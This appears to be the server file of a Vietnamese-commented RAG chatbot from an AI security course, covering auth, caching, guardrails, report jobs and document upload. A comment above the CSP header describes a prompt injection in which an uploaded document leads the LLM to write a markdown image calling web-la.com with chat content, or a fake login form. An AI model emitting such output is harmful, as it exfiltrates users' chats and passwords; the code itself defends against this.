// =======================================================================
// API VÀ TRANG CHAT: nhận câu hỏi của user, trả lời qua cache, guardrail và graph.
// Nhận cả yêu cầu viết báo cáo, nhưng chỉ ghi vào hàng đợi. research-worker.js mới là nơi viết.
// User yêu cầu báo cáo bằng 2 cách: bấm nút "Viết báo cáo" (POST /research), hoặc nhắn trong chat (POST /query).
//
// Từ cần biết:
// - thread_id: mã của 1 hội thoại, do trang chat tạo. VD "3f9a1c2e-...". Server dùng mã này để tìm lịch sử chat.
// - exact cache: câu trả lời đã lưu của câu hỏi giống hệt (cache.js).
// - semantic cache: câu trả lời đã lưu của câu hỏi khác chữ nhưng cùng ý (cache.js).
// - guardrail: bước kiểm tra câu hỏi (guard.js).
// - output guardrail: bước kiểm tra câu trả lời của LLM (output-guard.js).
// - graph: các bước tìm tài liệu rồi nhờ LLM viết câu trả lời (graph.js).
//
// Mỗi câu hỏi (POST /query) đi qua 4 bước. Bước nào có câu trả lời thì dừng ở bước đó:
//   1. Exact cache.
//   2. Guardrail: câu không hợp lệ hoặc câu chào thì trả câu soạn sẵn.
//   3. Semantic cache.
//   4. Graph: LLM viết câu trả lời mới, rồi output guardrail kiểm tra câu đó.
//      Câu ngoài phạm vi hoặc không có tài liệu thì graph trả câu soạn sẵn.
//      Câu yêu cầu viết báo cáo thì graph ghi yêu cầu vào hàng đợi, rồi trả câu soạn sẵn.
// Chỉ câu đầu tiên của hội thoại dùng cache. Từ câu thứ 2, server bỏ qua bước 1 và 3, và không lưu câu trả lời vào cache.
// User chào rồi mới hỏi thì câu hỏi đó vẫn được tính là câu đầu tiên.
//
// Vì sao guardrail đứng giữa 2 lớp cache:
// - Exact cache đứng trước được, vì câu hỏi phải qua guardrail rồi mới được lưu vào cache.
// - Semantic cache phải đứng sau, vì câu hỏi mới khác chữ với câu đã lưu nên chưa được kiểm tra.
//
// Cách chạy (cần Qdrant đã ingest, Bifrost, NeMo, Postgres, Ollama đang chạy):
//   node 07-ai-security-bootcamp/06-enterprise-rag/server.js            → mở http://127.0.0.1:8000
//     Thêm --no-prompts để log không in system prompt.
//   node 07-ai-security-bootcamp/06-enterprise-rag/ingest.js --watch    → chạy ở terminal khác, để file upload được ingest
//   node 07-ai-security-bootcamp/06-enterprise-rag/research-worker.js   → chạy ở terminal khác, để báo cáo được viết
// Redis tắt thì vẫn chat được, nhưng không có cache.
// =======================================================================

require("../../_shared/polyfill");

const crypto = require("crypto");
const fs = require("fs");
const path = require("path");

const express = require("express");
const { traceable } = require("langsmith/traceable");
const { z } = require("zod/v4");

const { logQuestion } = require("../helpers/log");

const {
  clearSessionCookie,
  login,
  logout,
  register,
  requireLogin,
  setSessionCookie,
  setupAuth,
} = require("./auth");
const {
  cacheKey,
  connectCache,
  getExactAnswer,
  getSemanticAnswer,
  saveAnswer,
} = require("./cache");
const config = require("./config");
const {
  ask,
  claimThread,
  deleteThread,
  getThreadMessages,
  isThreadOwner,
  listThreads,
  ragAgent,
  saveTurn,
  setupCheckpointer,
  splitReportRequest,
} = require("./graph");
const { checkMessage } = require("./guard");
const {
  checkLoginLimit,
  checkRateLimit,
  checkRegisterLimit,
  clearLoginAttempts,
  MAX_QUESTIONS,
} = require("./rate-limit");
const { setupResearchCheckpoints } = require("./research-checkpoint");
const {
  checkNewJob,
  createJob,
  getJob,
  listJobs,
  parseTopic,
  REPORT_LIMIT_ERROR,
  setupResearchJobs,
} = require("./research-jobs");
const { enableStepLog, logTotal, withLog } = require("./step-log");

const HOST = "127.0.0.1";
const PORT = Number(process.env.RAG_PORT) || 8000;
const UPLOAD_DIR = path.join(config.DATA_DIR, "true_data");
const MAX_UPLOAD_MB = 30;
// Thời gian tối đa cho cả câu hỏi. Mỗi service có giới hạn riêng, nhưng các bước chạy nối tiếp,
// nên vài service cùng chậm thì user phải chờ nhiều phút.
const REQUEST_TIMEOUT_MS = Number(process.env.RAG_TIMEOUT_MS) || 120_000;
const ERROR_REPLY = "Lỗi khi xử lý câu hỏi. Thử lại sau.";
const NO_REPORT_TOPIC_ERROR =
  'Chưa rõ chủ đề báo cáo. Bạn ghi thêm chủ đề, VD "Redis persistence, viết ngắn gọn".';
const THREAD_ID_PATTERN = /^[A-Za-z0-9-]{8,64}$/;

const LoginSchema = z.object({
  username: z.string().min(1).max(100),
  password: z.string().min(1).max(200),
});

const RegisterSchema = z.object({
  username: z.string().regex(/^[a-z0-9_-]{2,30}$/),
  password: z.string().min(8).max(200),
});

const QuerySchema = z.object({
  q: z.string().trim().min(1).max(2000),
  thread_id: z.string().regex(THREAD_ID_PATTERN),
});

const ResearchSchema = z.object({ topic: z.string() });

// Các hội thoại đang trả lời câu hỏi, hoặc đang bị xóa.
//
// Vì sao cần: user mở 2 tab và gửi 2 câu cùng lúc vào 1 hội thoại.
// Cả 2 câu cùng đọc 1 lịch sử chat cũ, rồi mỗi câu ghi lại 1 bản mới. Bản ghi sau đè bản ghi trước, nên mất 1 lượt hỏi đáp.
//
// Có 4 cách xử lý câu đến sau:
//   reject:    từ chối, user tự gửi lại.
//   enqueue:   xếp hàng, chờ câu trước xong rồi chạy.
//   interrupt: dừng câu trước, giữ phần đã chạy, rồi chạy câu mới.
//   rollback:  dừng câu trước, xóa phần đã chạy, rồi chạy câu mới.
// Server này dùng reject.
const runningThreads = new Set();
const BUSY_ERROR =
  "Hội thoại này đang trả lời một câu hỏi khác. Chờ xong rồi tải lại trang.";
const NOT_FOUND_ERROR = "Không có hội thoại này.";
const REPORT_NOT_FOUND_ERROR = "Không có báo cáo này.";

const app = express();

// Header CSP: trình duyệt chỉ được tải ảnh, script, CSS và gửi form về chính server này.
// Tài liệu upload có thể dụ LLM viết ![](https://web-la.com/?q=<nội dung chat>) vào câu trả lời.
// Không có header này thì trình duyệt tự tải ảnh đó, và nội dung chat bị gửi tới web-la.com.
// form-action: câu trả lời có thể chứa form đăng nhập giả, gửi mật khẩu tới trang lạ.
app.use((req, res, next) => {
  res.setHeader(
    "Content-Security-Policy",
    "default-src 'self'; img-src 'self' data:; form-action 'self'; base-uri 'none'; frame-ancestors 'none'",
  );
  next();
});

app.use(express.static(path.join(__dirname, "public")));

app.get("/vendor/marked.js", (req, res) => {
  res.sendFile(
    path.join(path.dirname(require.resolve("marked")), "marked.umd.js"),
  );
});

app.get("/vendor/purify.js", (req, res) => {
  res.sendFile(
    path.join(path.dirname(require.resolve("dompurify")), "purify.min.js"),
  );
});

app.get("/health", (req, res) => {
  res.json({ status: "ok" });
});

// Sơ đồ graph dạng Mermaid. Dán vào https://mermaid.live để xem hình.
app.get("/graph", async (req, res) => {
  const graph = await ragAgent.getGraphAsync();
  res.type("text/plain").send(graph.drawMermaid());
});

function sendTooManyAttempts(res, action, retryAfter) {
  res.set("Retry-After", String(retryAfter));
  res.status(429).json({
    error: `Bạn đã ${action} quá nhiều lần. Thử lại sau ${Math.ceil(retryAfter / 60)} phút.`,
  });
}

app.post("/register", express.json({ limit: "10kb" }), async (req, res) => {
  const parsed = RegisterSchema.safeParse(req.body);
  if (!parsed.success) {
    res.status(400).json({
      error:
        "Tên đăng nhập cần 2–30 ký tự: chữ thường không dấu, số, dấu _ hoặc -. Mật khẩu cần 8–200 ký tự.",
    });
    return;
  }
  const { username, password } = parsed.data;
  const limit = await checkRegisterLimit(req.ip);
  if (!limit.allowed) {
    sendTooManyAttempts(res, "đăng ký", limit.retryAfter);
    return;
  }
  const token = await register(username, password);
  if (!token) {
    res.status(409).json({ error: "Tên đăng nhập này đã có người dùng." });
    return;
  }
  setSessionCookie(res, token);
  res.status(201).json({ username });
});

app.post("/login", express.json({ limit: "10kb" }), async (req, res) => {
  const parsed = LoginSchema.safeParse(req.body);
  if (!parsed.success) {
    res.status(400).json({ error: "Cần username và password." });
    return;
  }
  const { username, password } = parsed.data;
  const limit = await checkLoginLimit(req.ip, username);
  if (!limit.allowed) {
    sendTooManyAttempts(res, "thử đăng nhập", limit.retryAfter);
    return;
  }
  const token = await login(username, password);
  if (!token) {
    res.status(401).json({ error: "Sai tên đăng nhập hoặc mật khẩu." });
    return;
  }
  await clearLoginAttempts(username);
  setSessionCookie(res, token);
  res.json({ username });
});

app.post("/logout", async (req, res) => {
  await logout(req);
  clearSessionCookie(res);
  res.status(204).end();
});

app.get("/me", requireLogin, (req, res) => {
  res.json({ username: req.userId });
});

/**
 * Đọc lịch sử chat, để gửi cho guardrail và để biết câu mới có phải câu đầu tiên của hội thoại không.
 *
 * Bỏ các tin nhắn sau:
 * - Tin có field guardrail khác null: dừng ở guardrail, bị graph từ chối, bị output guardrail chặn, hoặc gặp lỗi.
 *   VD user chào rồi mới hỏi "k8s là gì": bỏ câu chào thì câu này vẫn là câu đầu tiên, nên vẫn được dùng cache.
 * - Câu hỏi chưa có câu trả lời, VD server bị tắt lúc đang trả lời.
 *
 * Postgres vẫn giữ các tin này, nên trang chat vẫn hiện lại được khi mở hội thoại cũ.
 */
const loadHistory = withLog("history", async (threadId) => {
  const messages = await getThreadMessages(threadId);
  return messages
    .filter((message) => !message.guardrail)
    .filter(
      (message, i, all) =>
        message.role !== "user" || all[i + 1]?.role === "assistant",
    );
});
const saveTurnWithLog = withLog("save_turn", saveTurn);

function waitUntilAborted(promise, signal) {
  return new Promise((resolve, reject) => {
    promise.then(resolve, reject);
    if (signal.aborted) reject(signal.reason);
    signal.addEventListener("abort", () => reject(signal.reason), {
      once: true,
    });
  });
}

/**
 * Trả lời 1 câu hỏi: exact cache, guardrail, semantic cache, rồi tới graph.
 * Bước nào có câu trả lời thì dừng ở bước đó.
 *
 * @param {string} question Câu hỏi của user.
 * @param {string} threadId Mã của hội thoại.
 * @param {string} userId User đang đăng nhập, VD "an". Cache chỉ tìm trong các câu của user này.
 * @param {string} messageId Id của câu hỏi trong lịch sử chat.
 * @param {AbortSignal} signal Báo hết thời gian cho câu hỏi.
 * @returns {Promise<{answer: string, plan: string[], sources: object[], reportId?: string}>}
 * - plan: các bước đã chạy. VD ["Cache: exact hit", "Guardrail: skipped", "Graph: skipped"].
 * - sources: các chunk có citation trong câu trả lời, không phải mọi chunk đã gửi cho responder.
 *   VD responder viết "CronJob chạy job theo lịch [2]". [2] là citation, nên sources có chunk thứ 2:
 *     number: 2                            thứ tự của chunk trong các chunk gửi cho responder
 *     source: "true_data/cronjobs.docx"    file chứa chunk
 *     chunkIndex: 3                        vị trí của chunk trong file, đếm từ 0
 *     text: "..."                          nội dung chunk
 *   Câu trả lời không có citation (VD câu chào) thì sources là [].
 * - reportId: mã của báo cáo, chỉ có khi user yêu cầu viết báo cáo.
 */
async function runPipeline(question, threadId, userId, messageId, signal) {
  const history = await loadHistory(threadId);

  // key là null thì câu này không dùng cache: không tra, cũng không lưu. Có 2 trường hợp:
  // - Từ câu thứ 2 của hội thoại, vì user hay hỏi dựa vào câu trước. VD "Làm sao để tắt nó?":
  //   "nó" là CronJob hay autoscaling thì tùy hội thoại, nên câu trả lời của hội thoại này dễ sai ở hội thoại khác.
  // - Không đọc được danh sách tài liệu, nên cacheKey trả null.
  const key = history.length === 0 ? cacheKey(question, userId) : null;
  const exact = key
    ? await waitUntilAborted(getExactAnswer(key), signal)
    : null;
  if (exact) {
    await saveTurnWithLog(threadId, question, exact.answer, {
      messageId,
      sources: exact.sources,
    });
    return {
      ...exact,
      plan: ["Cache: exact hit", "Guardrail: skipped", "Graph: skipped"],
    };
  }

  const guard = await checkMessage(question, history, signal);
  if (!guard.passed) {
    await saveTurnWithLog(threadId, question, guard.reply, {
      messageId,
      guardrail: guard.intent,
    });
    return {
      answer: guard.reply,
      plan: [`Guardrail: ${guard.intent}`, "Graph: skipped"],
      sources: [],
    };
  }

  const similar = key
    ? await waitUntilAborted(getSemanticAnswer(question, userId), signal)
    : null;
  if (similar) {
    await saveTurnWithLog(threadId, question, similar.answer, {
      messageId,
      sources: similar.sources,
    });
    return {
      answer: similar.answer,
      sources: similar.sources,
      plan: [
        "Guardrail: passed",
        `Cache: semantic hit (similarity ${similar.similarity.toFixed(2)})`,
        "Graph: skipped",
      ],
    };
  }

  const result = await ask(question, threadId, { userId, messageId, signal });
  // sources rỗng thì không lưu vào cache. sources rỗng khi:
  // - Câu trò chuyện, câu yêu cầu viết báo cáo, câu bị từ chối, câu không tìm thấy tài liệu, hoặc câu trả lời bị output guardrail chặn.
  // - Responder không ghi citation nào trong câu trả lời. Khi đó không biết câu trả lời có đúng với tài liệu không.
  if (key && result.sources.length > 0) {
    // Không await, để user nhận câu trả lời ngay, không phải chờ embed câu hỏi và ghi Redis.
    saveAnswer(key, question, result).catch((error) => {
      console.error(`Không lưu được cache: ${error.message}`);
    });
  }
  return {
    ...result,
    plan: [
      "Guardrail: passed",
      ...(key ? ["Cache: miss"] : []),
      ...result.plan,
    ],
  };
}

/**
 * Chạy runPipeline và ghi thành 1 trace tên rag_query trên LangSmith.
 * Trace gồm input, output, thời gian của runPipeline và của các hàm con có bọc traceable.
 * Nhờ thread_id, LangSmith gom được các câu hỏi cùng hội thoại.
 *
 * Câu hỏi, chunk và câu trả lời đều được gửi lên LangSmith (cloud).
 * Không muốn gửi thì đặt LANGSMITH_TRACING=false trong .env.
 */
function answerQuestion(question, threadId, userId, messageId, signal) {
  // Bọc thêm 1 hàm để input trên trace chỉ có question và threadId, không có signal.
  const run = (q, id) => runPipeline(q, id, userId, messageId, signal);
  return traceable(run, {
    name: "rag_query",
    run_type: "chain",
    metadata: { thread_id: threadId },
  })(question, threadId);
}

/** Lưu lượt bị lỗi vào lịch sử chat, đánh dấu "ERROR". Không lưu được thì chỉ in log, để user vẫn nhận câu báo lỗi. */
async function saveErrorTurn(threadId, question, messageId) {
  try {
    await saveTurnWithLog(threadId, question, ERROR_REPLY, {
      messageId,
      guardrail: "ERROR",
    });
  } catch (error) {
    console.error(`Không lưu được lượt bị lỗi: ${error.message}`);
  }
}

async function sendAnswer(res, question, threadId, userId, signal) {
  const messageId = crypto.randomUUID();
  try {
    const start = Date.now();
    logQuestion(question, `${userId}, thread ${threadId}`);
    const result = await answerQuestion(
      question,
      threadId,
      userId,
      messageId,
      signal,
    );
    logTotal(result.plan, Date.now() - start);
    res.json({
      question,
      answer: result.answer,
      thought_process: result.plan,
      sources: result.sources,
      report_id: result.reportId ?? null,
    });
  } catch (error) {
    // Chi tiết lỗi chỉ in ở server. Gửi cho trình duyệt thì lộ URL nội bộ, tên model, có khi cả prompt.
    console.error(`POST /query lỗi, thread_id=${threadId}:`, error);
    await saveErrorTurn(threadId, question, messageId);
    res.status(500).json({ error: ERROR_REPLY });
  }
}

app.post(
  "/query",
  requireLogin,
  express.json({ limit: "10kb" }),
  async (req, res) => {
    const parsed = QuerySchema.safeParse(req.body);
    if (!parsed.success) {
      res.status(400).json({
        error:
          "Cần q (1–2000 ký tự) và thread_id (8–64 ký tự: chữ, số, dấu -).",
      });
      return;
    }
    const { q, thread_id } = parsed.data;
    const { userId } = req;
    const runningKey = `${userId}:${thread_id}`;
    if (runningThreads.has(runningKey)) {
      res.status(409).json({ error: BUSY_ERROR });
      return;
    }
    runningThreads.add(runningKey);
    try {
      const signal = AbortSignal.timeout(REQUEST_TIMEOUT_MS);
      const limit = await waitUntilAborted(checkRateLimit(userId), signal);
      if (!limit.allowed) {
        res.set("Retry-After", String(limit.retryAfter));
        res.status(429).json({
          error: `Bạn chỉ được hỏi ${MAX_QUESTIONS} câu mỗi phút. Thử lại sau ${limit.retryAfter} giây.`,
        });
        return;
      }
      if (!(await claimThread(thread_id, userId))) {
        res.status(404).json({ error: NOT_FOUND_ERROR });
        return;
      }
      await sendAnswer(res, q, thread_id, userId, signal);
    } finally {
      runningThreads.delete(runningKey);
    }
  },
);

app.get("/threads", requireLogin, async (req, res) => {
  res.json(await listThreads(req.userId));
});

app.get("/threads/:threadId", requireLogin, async (req, res) => {
  const { threadId } = req.params;
  if (!THREAD_ID_PATTERN.test(threadId)) {
    res.status(400).json({ error: "thread_id không hợp lệ." });
    return;
  }
  const messages = (await isThreadOwner(threadId, req.userId))
    ? await getThreadMessages(threadId)
    : [];
  if (messages.length === 0) {
    res.status(404).json({ error: NOT_FOUND_ERROR });
    return;
  }
  res.json({ id: threadId, messages });
});

app.delete("/threads/:threadId", requireLogin, async (req, res) => {
  const { threadId } = req.params;
  if (!THREAD_ID_PATTERN.test(threadId)) {
    res.status(400).json({ error: "thread_id không hợp lệ." });
    return;
  }
  const runningKey = `${req.userId}:${threadId}`;
  // Xóa lúc graph đang chạy thì graph ghi lại ngay sau đó, nên hội thoại vẫn còn 1 phần trong database.
  if (runningThreads.has(runningKey)) {
    res.status(409).json({ error: BUSY_ERROR });
    return;
  }
  runningThreads.add(runningKey);
  try {
    if (!(await isThreadOwner(threadId, req.userId))) {
      res.status(404).json({ error: NOT_FOUND_ERROR });
      return;
    }
    await deleteThread(threadId);
    res.status(204).end();
  } finally {
    runningThreads.delete(runningKey);
  }
});

function sendJob(res, { jobId, isOverLimit, isNew }) {
  if (isOverLimit) {
    res.status(429).json({ error: REPORT_LIMIT_ERROR });
    return;
  }
  res.status(isNew ? 202 : 200).json({ job_id: jobId });
}

app.post(
  "/research",
  requireLogin,
  express.json({ limit: "10kb" }),
  async (req, res) => {
    const parsed = ResearchSchema.safeParse(req.body);
    const typed = parseTopic(parsed.data?.topic ?? "");
    if (typed.error) {
      res.status(400).json({ error: typed.error });
      return;
    }
    const { userId } = req;
    const signal = AbortSignal.timeout(REQUEST_TIMEOUT_MS);
    // Chủ đề bị guardrail chặn không thành job, nên không tính vào 5 báo cáo trong 24 giờ.
    // Vẫn phải giới hạn số lần gửi, vì mỗi lần kiểm tra chủ đề có thể tốn 1 lần gọi LLM.
    const limit = await waitUntilAborted(checkRateLimit(userId), signal);
    if (!limit.allowed) {
      res.set("Retry-After", String(limit.retryAfter));
      res.status(429).json({
        error: `Bạn gửi quá nhanh. Thử lại sau ${limit.retryAfter} giây.`,
      });
      return;
    }

    // Tách cả ở đây, vì user có thể gõ "k8s, viết vui vẻ, dưới 500 từ" rồi bấm nút.
    // Không tách thì cả câu được đem đi tìm tài liệu, và dễ tìm ra kết quả lạc đề.
    const { reportTopic, writingRequest } = await splitReportRequest(
      typed.topic,
      signal,
    );
    if (!reportTopic) {
      res.status(400).json({ error: NO_REPORT_TOPIC_ERROR });
      return;
    }
    const { topic, error } = parseTopic(reportTopic);
    if (error) {
      res.status(400).json({ error });
      return;
    }

    // Kiểm tra trước guardrail, để không gọi guardrail khi chắc chắn không tạo job mới.
    const early = await checkNewJob(userId, topic, writingRequest);
    if (early.jobId || early.isOverLimit) {
      sendJob(res, early);
      return;
    }
    // Kiểm tra cả câu user gõ, vì phần cách viết cũng được gửi cho writer.
    const guard = await checkMessage(typed.topic, [], signal);
    if (!guard.passed) {
      res.status(422).json({ error: guard.reply });
      return;
    }
    sendJob(res, await createJob(userId, topic, writingRequest));
  },
);

app.get("/research", requireLogin, async (req, res) => {
  res.json(await listJobs(req.userId));
});

app.get("/research/:jobId", requireLogin, async (req, res) => {
  const { jobId } = req.params;
  if (!z.uuid().safeParse(jobId).success) {
    res.status(400).json({ error: "job_id không hợp lệ." });
    return;
  }
  const job = await getJob(jobId, req.userId);
  if (!job) {
    res.status(404).json({ error: REPORT_NOT_FOUND_ERROR });
    return;
  }
  res.json(job);
});

function isValidFileName(name) {
  return (
    name.length <= 200 &&
    !name.startsWith(".") &&
    !/[<>:"/\\|?*\p{Cc}]/u.test(name) &&
    !/^(con|prn|aux|nul|com\d|lpt\d)\./i.test(name)
  );
}

// Lưu 1 file vào data/true_data. Chatbot chỉ tìm được nội dung file sau khi file được ingest:
// - Đang chạy `ingest.js --watch`: file mới được ingest tự động.
// - Không chạy --watch: phải tự chạy `ingest.js` sau khi upload.
// Mọi user dùng chung kho tài liệu, nên 1 file xấu ảnh hưởng tới câu trả lời của mọi user.
app.post(
  "/documents",
  requireLogin,
  express.raw({
    type: "application/octet-stream",
    limit: `${MAX_UPLOAD_MB}mb`,
  }),
  (req, res) => {
    if (!Buffer.isBuffer(req.body) || req.body.length === 0) {
      res.status(415).json({
        error:
          "Gửi nội dung file làm body, kèm Content-Type: application/octet-stream.",
      });
      return;
    }

    const fileName = String(req.query.filename || "");
    if (!isValidFileName(fileName)) {
      res.status(400).json({ error: "Tên file không hợp lệ." });
      return;
    }
    if (!config.SUPPORTED_EXTS.includes(path.extname(fileName).toLowerCase())) {
      res.status(400).json({
        error: `Chỉ nhận file ${config.SUPPORTED_EXTS.join(", ")}.`,
      });
      return;
    }

    try {
      fs.writeFileSync(path.join(UPLOAD_DIR, fileName), req.body, {
        flag: "wx",
      });
    } catch (error) {
      if (error.code === "EEXIST") {
        res.status(409).json({ error: `Đã có file ${fileName}.` });
        return;
      }
      throw error;
    }

    console.log(`POST /documents: đã lưu true_data/${fileName}`);
    res.status(201).json({
      filename: fileName,
      message:
        "Đã lưu. Nếu ingest.js --watch đang chạy, file được ingest sau vài giây.",
    });
  },
);

app.use((error, req, res, next) => {
  if (error.type === "entity.too.large") {
    const message =
      req.path === "/documents"
        ? `File lớn hơn ${MAX_UPLOAD_MB} MB.`
        : "Nội dung gửi lên quá dài.";
    res.status(413).json({ error: message });
    return;
  }
  if (error.type === "entity.parse.failed") {
    res.status(400).json({ error: "Body không phải JSON hợp lệ." });
    return;
  }
  if (error.status >= 400 && error.status < 500) {
    res.status(error.status).json({ error: "Request không hợp lệ." });
    return;
  }
  console.error(`${req.method} ${req.path} lỗi:`, error);
  res.status(500).json({ error: "Lỗi server." });
});

function startServer() {
  app.listen(PORT, HOST, (error) => {
    if (error) {
      console.error(`Không mở được ${HOST}:${PORT}: ${error.message}`);
      process.exit(1);
    }
    console.log(`Trang chat: http://${HOST}:${PORT}`);
  });
}

enableStepLog();
connectCache();
setupCheckpointer()
  .then(setupAuth)
  .then(setupResearchJobs)
  .then(setupResearchCheckpoints)
  .then(startServer)
  .catch((error) => {
    console.error(`Không kết nối được Postgres: ${error.message}`);
    process.exit(1);
  });
